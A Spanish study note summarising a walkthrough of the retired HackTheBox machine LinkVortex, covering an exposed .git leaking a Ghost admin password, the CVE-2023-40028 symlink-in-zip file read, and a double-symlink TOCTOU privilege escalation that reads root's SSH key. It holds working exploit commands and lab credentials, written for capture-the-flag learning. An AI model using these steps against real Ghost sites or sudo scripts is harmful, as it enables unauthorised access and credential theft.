---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/LinkVortex"
formato: máquina
leido: 
aliases:
  - HTB LinkVortex
  - LinkVortex
tags:
  - dominio/web
  - plataforma/linux
---

# @htb-linkvortex

## De qué va

Máquina **LinkVortex** de HackTheBox (Linux, Fácil, retirada). Cadena **web → root**: un **`.git` expuesto** filtra una pass del panel **Ghost**, un **arbitrary file read** (CVE-2023-40028, por symlink en un zip) saca más credenciales, y el privesc explota un **TOCTOU** en un script de sudo con doble symlink.

## Cadena en una línea

`nmap` → Ghost 5.58 en `linkvortex.htb` → `ffuf` vhosts → `dev.linkvortex.htb` con **`.git` expuesto** → `git-dumper` + `git diff` revelan `admin@linkvortex.htb:OctopiFociPilfer45` → login en `/ghost` → **CVE-2023-40028**: subo un zip con un **symlink** a `/etc/passwd` → leo `config.production.json` → creds de `bob` → SSH → `sudo -l`: `clean_symlink.sh *.png` → **TOCTOU** con doble symlink lee `/root/.ssh/id_rsa` → `ssh root`.

## Reconocimiento — subdominios y .git

> **Técnica:** [[MOC - Reconocimiento web]] · [[Fuzzing de subdominios y vhosts - matriz de referencia]] · [[Rutas web sensibles - matriz de referencia]]
>
> 1. `nmap` → 22 y 80. El 80 es un blog **Ghost 5.58** (`robots.txt` expone `/ghost/`).
> 2. `ffuf` de vhosts → `dev.linkvortex.htb`; `ffuf` de dirs → **`.git` expuesto**.
> 3. `git-dumper` + `git status`/`git diff` → un test cambió la pass a `OctopiFociPilfer45`; el autor del blog es `admin@linkvortex.htb` → par de credenciales.

^recon

## Foothold — Ghost CVE-2023-40028 (symlink file read)

> **Técnica:** [[CVE-2023-40028 - Ghost symlink arbitrary file read]] · [[File upload - XXE por archivo]] (patrón symlink-en-zip) · [[Búsqueda de credenciales en Linux - matriz de referencia]]
>
> 1. Login en `/ghost` con las creds del `.git`. Ghost 5.58 es vulnerable a **CVE-2023-40028**: *Import content* descomprime un zip y sigue symlinks.
>    ```bash
>    mkdir -p exploit/content/images/
>    ln -s /etc/passwd exploit/content/images/test-file.png
>    zip -r -y exploit.zip exploit/   # -y conserva el symlink
>    ```
> 2. Subo el zip en *Settings → Labs → Import content* y leo el destino: `curl http://linkvortex.htb/content/images/test-file.png`.
> 3. Apunto el symlink a `/var/lib/ghost/config.production.json` → creds SMTP de `bob:fibber-talented-worth`.
> 4. **Confirma:** `ssh bob@linkvortex.htb`; `user.txt`.

^foothold

## Root — TOCTOU en script de sudo (doble symlink)

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (sudo) · [[MOC - Race conditions]] · [[Race - subestado oculto]]
>
> 1. `sudo -l` → `NOPASSWD: /usr/bin/bash /opt/ghost/clean_symlink.sh *.png`. El script: si el symlink apunta a algo con "etc"/"root" lo borra (**check**); si no, lo mueve a cuarentena y (con `CHECK_CONTENT=true`) hace `cat` (**use**).
> 2. **TOCTOU** con doble symlink: `test.png → /home/bob/test.txt → /root/.ssh/id_rsa`. El check mira `test.png` (apunta a un `.txt` inocuo), pero el `cat` final resuelve toda la cadena:
>    ```bash
>    ln -sf /root/.ssh/id_rsa test.txt
>    ln -sf /home/bob/test.txt test.png
>    CHECK_CONTENT=true sudo /usr/bin/bash /opt/ghost/clean_symlink.sh ./test.png
>    ```
> 3. **Confirma:** el script imprime la clave privada de root → `ssh -i root_key root@linkvortex.htb`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[Rutas web sensibles - matriz de referencia]] · [[Búsqueda de credenciales en Linux - matriz de referencia]] · [[MOC - Race conditions]] (TOCTOU) · [[Enumeración de privesc Linux - matriz de referencia]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-linkvortex`)
- [ ] Candidato a zettel: **CVE-2023-40028** — Ghost sigue symlinks al importar contenido → lectura arbitraria autenticada. Enlace naranja arriba.
- [ ] Candidato a fila de matriz (`[[Race - superficies y sub-estados]]`): **TOCTOU de symlink en script privilegiado** — check sobre el target, use tras resolver; se gana con doble symlink o swap en la ventana.

## Notas

Dos ideas: **el `.git` es loot de código y de secretos** (el `git diff` entrega la pass), y el privesc es un **TOCTOU clásico** — el script valida el destino del symlink pero lo vuelve a resolver al leer; un doble symlink hace que el check y el use vean targets distintos.
